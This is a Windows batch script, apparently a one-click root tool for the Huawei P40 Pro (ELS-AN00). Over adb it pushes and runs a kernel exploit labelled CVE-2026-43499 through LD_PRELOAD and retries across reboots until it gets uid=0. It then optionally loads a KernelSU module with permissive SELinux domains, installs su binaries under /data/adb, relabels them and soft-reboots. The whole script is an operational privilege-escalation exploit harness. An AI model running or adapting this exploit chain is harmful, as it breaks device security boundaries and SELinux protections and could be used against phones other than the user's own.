@echo off
chcp 936 >nul
setlocal enabledelayedexpansion
title P40-ELS-AN00 Root (CVE-2026-43499)

rem ================= 参数（与 root.py 一致：rounds=N force ksu）=================
set "ROUNDS="
set "FORCE=0"
set "IFKSU=0"
for %%A in (%*) do (
  for /f "tokens=1,2 delims==" %%k in ("%%A") do (
    if /i "%%k"=="rounds" set "ROUNDS=%%l"
    if /i "%%k"=="force" set "FORCE=1"
    if /i "%%k"=="ksu" set "IFKSU=1"
  )
)
if not defined ROUNDS set "ROUNDS=3"
if not defined POST_INS_ROUTE set "POST_INS_ROUTE=1"

rem ================= 配置 =================
set "ADB=adb"
set "PKG=%~dp0.."
set "RDIR=/data/local/tmp"
set "KSUDIR=%RDIR%/ksu"
set "SETTLE=45"
set "LOGDIR=%~dp0logs"
if not exist "%LOGDIR%" mkdir "%LOGDIR%"
set "LOG=%LOGDIR%\p40root_%RANDOM%%RANDOM%.log"
set "TMPF=%LOGDIR%\p40_tmp.txt"

rem 环境变量（与参考稳定流程一致）
set "ENVSTR=LD_PRELOAD=%RDIR%/cve.so EXP_LOG=1 ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=8 SVC_PERM=1 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 /system/bin/true"

set "MGRUID="
set "MGRPKG="
set "KSUENV="

call :say "============================================================"
call :say "   P40 Pro (ELS-AN00) 一键 root  CVE-2026-43499"
call :say "   重启重试轮数: %ROUNDS%   日志: %LOG%"
call :say "============================================================"
> "%LOG%" echo [p40root] %DATE% %TIME%

rem ============ 阶段0：已有 root 就跳过 ============
%ADB% push "%PKG%\bin\hu" %RDIR%/hu <nul >> "%LOG%" 2>&1
%ADB% shell chmod 755 %RDIR%/hu <nul >> "%LOG%" 2>&1
%ADB% shell %RDIR%/hu -c id <nul > "%TMPF%" 2>nul
findstr /c:"uid=0" "%TMPF%" >nul 2>&1
if errorlevel 1 goto :PHASE0_DONE
if "!FORCE!"=="0" (
  call :say "  [i] 检测到 root 通道仍活着，跳过提权"
  goto :DONE
)
:PHASE0_DONE

set /a N=0
:ROUND
set /a N+=1
if %N% GTR %ROUNDS% goto :FAILED
call :say ""
call :say "===== 第 %N%/%ROUNDS% 轮：重启设备 ====="
%ADB% reboot >> "%LOG%" 2>&1
timeout /t 25 /nobreak >nul

rem 等待 boot 完成
set "BOOTED=0"
for /l %%i in (1,1,60) do (
  %ADB% shell getprop sys.boot_completed <nul 2>nul | findstr /c:"1" >nul && (
    set "BOOTED=1"
    goto :WAITSETTLE
  )
  timeout /t 3 /nobreak >nul
)
:WAITSETTLE
if "%BOOTED%"=="0" (
  call :say "  [!] 等待开机超时，重试"
  goto :ROUND
)
call :say "  设备已开机，等待 %SETTLE% 秒稳定..."
timeout /t %SETTLE% /nobreak >nul
set /a M=N %% 6
if !M! EQU 5 (
  call :say "  设备失败多次，间隔3分钟再试"
  set /a COOL=180-SETTLE
  timeout /t !COOL! /nobreak >nul
)

rem ============ 阶段1：推文件 ============
call :say "  推送文件..."
%ADB% push "%PKG%\bin\cve-2026-43499" %RDIR%/cve.so <nul >> "%LOG%" 2>&1
%ADB% push "%PKG%\bin\cve-exp64" %RDIR%/exp64 <nul >> "%LOG%" 2>&1
%ADB% push "%PKG%\bin\hu" %RDIR%/hu <nul >> "%LOG%" 2>&1
%ADB% shell "chmod 755 %RDIR%/cve.so %RDIR%/exp64 %RDIR%/hu" <nul >> "%LOG%" 2>&1

if "!IFKSU!"=="0" goto :KSU_SKIP
%ADB% shell "mkdir -p %KSUDIR%" <nul >> "%LOG%" 2>&1
if not exist "%PKG%\bin\ksu\ksu.ko" call :say "  [!] 缺少 %PKG%\bin\ksu\ksu.ko（LOAD_KSU 将失败）"
if exist "%PKG%\bin\ksu\ksu.ko" %ADB% push "%PKG%\bin\ksu\ksu.ko" %KSUDIR%/ksu.ko <nul >> "%LOG%" 2>&1
if not exist "%PKG%\bin\ksu\ksu_load_run" call :say "  [!] 缺少 %PKG%\bin\ksu\ksu_load_run（relay 加载将失败）"
if exist "%PKG%\bin\ksu\ksu_load_run" %ADB% push "%PKG%\bin\ksu\ksu_load_run" %KSUDIR%/ksu_load_run <nul >> "%LOG%" 2>&1
if exist "%PKG%\bin\ksu\ksu_load_run" %ADB% shell "chmod 755 %KSUDIR%/ksu_load_run" <nul >> "%LOG%" 2>&1
if exist "%PKG%\bin\ksu\su_fdchan" (
    %ADB% push "%PKG%\bin\ksu\su_fdchan" %KSUDIR%/su_fdchan <nul >> "%LOG%" 2>&1
    %ADB% shell "chmod 755 %KSUDIR%/su_fdchan" <nul >> "%LOG%" 2>&1
)
%ADB% shell "cmd package list packages -U | grep me.weishu.kernelsu" <nul > "%LOGDIR%\p40_kg_uid_ksu.txt" 2>nul
for /f "tokens=3 delims=:" %%a in (%LOGDIR%\p40_kg_uid_ksu.txt) do set "MGRUID=%%a"
set "MGRUID=%MGRUID: =%"
set "MGRPKG=me.weishu.kernelsu"
if "%MGRUID%"=="" goto :KSU_BKS_DETECT
goto :KSU_DET_DONE
:KSU_BKS_DETECT
%ADB% shell "cmd package list packages -U | grep resukisu" <nul > "%LOGDIR%\p40_kg_uid_bks.txt" 2>nul
for /f "tokens=3 delims=:" %%a in (%LOGDIR%\p40_kg_uid_bks.txt) do set "MGRUID=%%a"
set "MGRUID=%MGRUID: =%"
set "MGRPKG=com.resukisu.resukisu"
:KSU_DET_DONE
if "!MGRUID!"=="" (call :say "  [!] 未找到 KernelSU/BakaSU 管理器：模块仍将不带 _manager_uid 加载") else (call :say "  KSU manager: !MGRPKG! uid=!MGRUID!")
set "KSUENV=LOAD_KSU=1 KSU_MANAGER_UID=!MGRUID! KSU_KO=%KSUDIR%/ksu.ko KSU_ALLOW_SHELL=1 KSU_FAKE_POLICY=1 KSU_BITMAP_ENABLED=1 KSU_PERMISSIVE_DOMAINS=u:r:init:s0,u:r:toolbox:s0,u:r:zygote:s0,u:r:system_server:s0,u:r:shell:s0,u:r:dex2oat:s0,u:r:installd:s0 KSU_SU_DOMAIN=auto KSU_SU_PATH=/data/adb/su KSU_SU_REDIRECT_PATH=/data/adb/su KSU_SR_STAT_REDIRECT=1 POST_INS_ROUTE=%POST_INS_ROUTE%"
:KSU_SKIP

rem ============ 阶段2：清理并运行 ============
call :say "  运行 exploit（约 30~120 秒）..."
%ADB% shell "rm -f %RDIR%/exp.log %RDIR%/.cve_miscfops_poison" <nul >> "%LOG%" 2>&1
set "KSU_RUNENV=%ENVSTR: /system/bin/true=%"
%ADB% shell "cd %RDIR% && %KSU_RUNENV% %KSUENV% /system/bin/true" <nul > "%LOGDIR%\p40_run.txt" 2>&1

rem ============ 阶段3：判定 ============
findstr /i /c:"checkroot_ref cleared" "%LOGDIR%\p40_run.txt" >nul 2>&1 && call :say "  [OK] checkroot_ref (SETIDS) 已清零并回读校验" || call :say "  [!] 未见 checkroot_ref cleared（SETIDS 治理未确认）"
%ADB% shell "grep -E 'redirect live|root=1|exploit completed' %RDIR%/exp.log" <nul > "%TMPF%" 2>nul
findstr /c:"redirect live" "%TMPF%" >nul 2>&1
if errorlevel 1 (
  call :say "  [-] 本轮 CFI 未落地（日志见 %LOG%）"
  %ADB% shell "grep -E 'ENOTTY|left patched|misc_fops mismatch' %RDIR%/exp.log" <nul >> "%LOG%" 2>&1
  goto :ROUND
)

%ADB% shell %RDIR%/hu -c id <nul > "%TMPF%" 2>nul
findstr /c:"uid=0" "%TMPF%" >nul 2>&1
if errorlevel 1 (
  call :say "  [!] 提权成功但 hu 暂时连不上，重启重试"
  goto :ROUND
)

call :say ""
call :say "  [OK] 提权成功！"
type "%TMPF%"
%ADB% shell %RDIR%/hu -c "grep CapEff /proc/self/status" <nul
if "!IFKSU!"=="1" call :KSU_POST
goto :DONE

:KSU_POST
call :say ""
call :say "===== KSU 加载结果 / ELS userland / soft-reboot ====="
%ADB% shell "grep kernelsu /proc/modules" <nul > "%TMPF%" 2>nul
findstr /c:"kernelsu" "%TMPF%" >nul
if errorlevel 1 goto :KSU_POST_NOLIVE
call :say "  [OK] kernelsu 模块已 Live"
if not exist "%PKG%\bin\ksu\ksud" goto :KSU_USERLAND_MISSING
if not exist "%PKG%\bin\ksu\ksud.real" goto :KSU_USERLAND_MISSING
if not exist "%PKG%\bin\ksu\su_fdchan" goto :KSU_USERLAND_MISSING
if not "!MGRPKG!"=="" %ADB% shell "am force-stop !MGRPKG!" <nul >> "%LOG%" 2>&1
%ADB% push "%PKG%\bin\ksu\ksud" %KSUDIR%/ksud <nul >> "%LOG%" 2>&1
%ADB% push "%PKG%\bin\ksu\ksud.real" %KSUDIR%/ksud.real <nul >> "%LOG%" 2>&1
%ADB% push "%PKG%\bin\ksu\su_fdchan" %KSUDIR%/su_fdchan <nul >> "%LOG%" 2>&1
%ADB% push "%PKG%\bin\ksu\fix_perms.sh" %KSUDIR%/fix_perms.sh <nul >> "%LOG%" 2>&1
%ADB% shell "chmod 755 %KSUDIR%/ksud %KSUDIR%/ksud.real %KSUDIR%/su_fdchan" <nul >> "%LOG%" 2>&1
%ADB% shell "chmod 644 %KSUDIR%/fix_perms.sh" <nul >> "%LOG%" 2>&1
%ADB% shell "%RDIR%/hu -c 'mkdir -p /data/adb/ksu/bin; rm -f /data/adb/ksud /data/adb/ksu/bin/ksud /data/adb/ksu/bin/ksud.real /data/adb/su /data/adb/ksu/bin/su_fdchan /data/adb/ksu/bin/ksuinit; cp %KSUDIR%/ksud /data/adb/ksu/bin/ksud; cp %KSUDIR%/ksud.real /data/adb/ksu/bin/ksud.real; cp %KSUDIR%/su_fdchan /data/adb/su; cp %KSUDIR%/su_fdchan /data/adb/ksu/bin/su_fdchan; chmod 0711 /data/adb; chmod 0700 /data/adb/ksu; chmod 0755 /data/adb/ksu/bin; chown 0:0 /data/adb/ksu/bin/ksud /data/adb/ksu/bin/ksud.real /data/adb/su /data/adb/ksu/bin/su_fdchan; chmod 755 /data/adb/ksu/bin/ksud /data/adb/ksu/bin/ksud.real /data/adb/su /data/adb/ksu/bin/su_fdchan; chcon u:object_r:system_file:s0 /data/adb/su /data/adb/ksu/bin/su_fdchan 2>/dev/null || true; chcon u:object_r:ksu_file:s0 /data/adb/ksu/bin/ksud /data/adb/ksu/bin/ksud.real 2>/dev/null || chcon u:object_r:system_file:s0 /data/adb/ksu/bin/ksud /data/adb/ksu/bin/ksud.real 2>/dev/null || true; ln -s /data/adb/ksu/bin/ksud /data/adb/ksud; ln -sf /data/adb/su /data/adb/ksu/bin/su; ln -sfn /data/adb/ksud /data/adb/ksu/bin/resetprop'" <nul >> "%LOG%" 2>&1
%ADB% shell "%RDIR%/hu -c '/data/adb/ksu/bin/su -c sh %KSUDIR%/fix_perms.sh'" <nul >> "%LOG%" 2>&1
%ADB% shell "%RDIR%/hu -c '/data/adb/ksu/bin/ksud --self-check'" <nul > "%TMPF%" 2>&1
type "%TMPF%"
findstr /c:"uapi_version=7" "%TMPF%" >nul
if errorlevel 1 goto :KSU_SELFCHECK_FAIL
%ADB% shell "%RDIR%/hu -c 'ls -lZ /data/adb/ksud /data/adb/ksu/bin/ksud /data/adb/ksu/bin/ksud.real /data/adb/su /data/adb'" <nul >> "%LOG%" 2>&1
%ADB% shell "/data/adb/su -c id" <nul > "%TMPF%" 2>&1
type "%TMPF%"
findstr /c:"uid=0" "%TMPF%" >nul && call :say "  [OK] /data/adb/su 可用" || call :say "  [!] /data/adb/su 验证失败"
%ADB% shell "su -c id" <nul > "%TMPF%" 2>&1
type "%TMPF%"
findstr /c:"uid=0" "%TMPF%" >nul && call :say "  [OK] su 命令可用" || call :say "  [!] su 命令不可用（检查 /data/adb 权限、sucompat、allow_shell）"
%ADB% shell "%RDIR%/hu -c '/data/adb/ksu/bin/su 2000 -c id'" <nul > "%TMPF%" 2>&1
type "%TMPF%"
findstr /c:"uid=2000" "%TMPF%" >nul && call :say "  [OK] su 2000 可用" || call :say "  [!] su 2000 不可用（ZygiskNext 导出分享会失败）"
if exist "%PKG%\bin\ksu\ksuinit" (
    %ADB% push "%PKG%\bin\ksu\ksuinit" %KSUDIR%/ksuinit <nul >> "%LOG%" 2>&1
    %ADB% shell "%RDIR%/hu -c 'cp %KSUDIR%/ksuinit /data/adb/ksu/bin/ksuinit; chown 0:0 /data/adb/ksu/bin/ksuinit; chmod 755 /data/adb/ksu/bin/ksuinit; chcon u:object_r:system_file:s0 /data/adb/ksu/bin/ksuinit 2>/dev/null || true'" <nul >> "%LOG%" 2>&1
)
%ADB% shell "%RDIR%/hu -c 'for f in /data/adb/ksu/bin/busybox /data/adb/ksu/bin/bootctl; do if [ -f "$f" ]; then chown 0:0 "$f"; chmod 755 "$f"; chcon u:object_r:system_file:s0 "$f" 2>/dev/null || true; fi; done'" <nul >> "%LOG%" 2>&1
%ADB% shell "%RDIR%/hu -c '/data/adb/ksu/bin/su -c sh %KSUDIR%/fix_perms.sh'" <nul >> "%LOG%" 2>&1
%ADB% shell "/data/adb/su -c 'rm -rf /data/adb/lspd; for p in $(pidof lspd); do kill -9 $p; done'" <nul >> "%LOG%" 2>&1
%ADB% shell "%RDIR%/hu -c 'rm -f /dev/.dd_done; ln -s /dev/null /dev/.dd_done'" <nul >> "%LOG%" 2>&1
%ADB% shell "/data/adb/su -c '/data/adb/ksu/bin/ksud soft-reboot'" <nul >> "%LOG%" 2>&1
call :say "  [i] 已请求 ksud soft-reboot（内部执行 post-fs-data/services）"
call :say "      等待 Android 软重启完成后打开管理器；ZygiskNext 服务应已拉起"
exit /b 0
:KSU_SELFCHECK_FAIL
call :say "  [!] self-check 失败，跳过 soft-reboot；先排查 ksud wrapper/设备节点"
exit /b 0

:KSU_USERLAND_MISSING
call :say "  [!] 缺少 bin/ksu/ksud、ksud.real 或 su_fdchan（ELS userland 未安装）"
exit /b 0
:KSU_POST_NOLIVE
call :say "  [!] /proc/modules 无 kernelsu：LOAD_KSU 未加载成功（看 exp.log 的 ksu: 行 / dmesg）"
exit /b 0

:DONE
call :say ""
call :say "  临时 root：完整重启设备会失效；soft-reboot 后等待开机完成再打开管理器"
exit /b 0
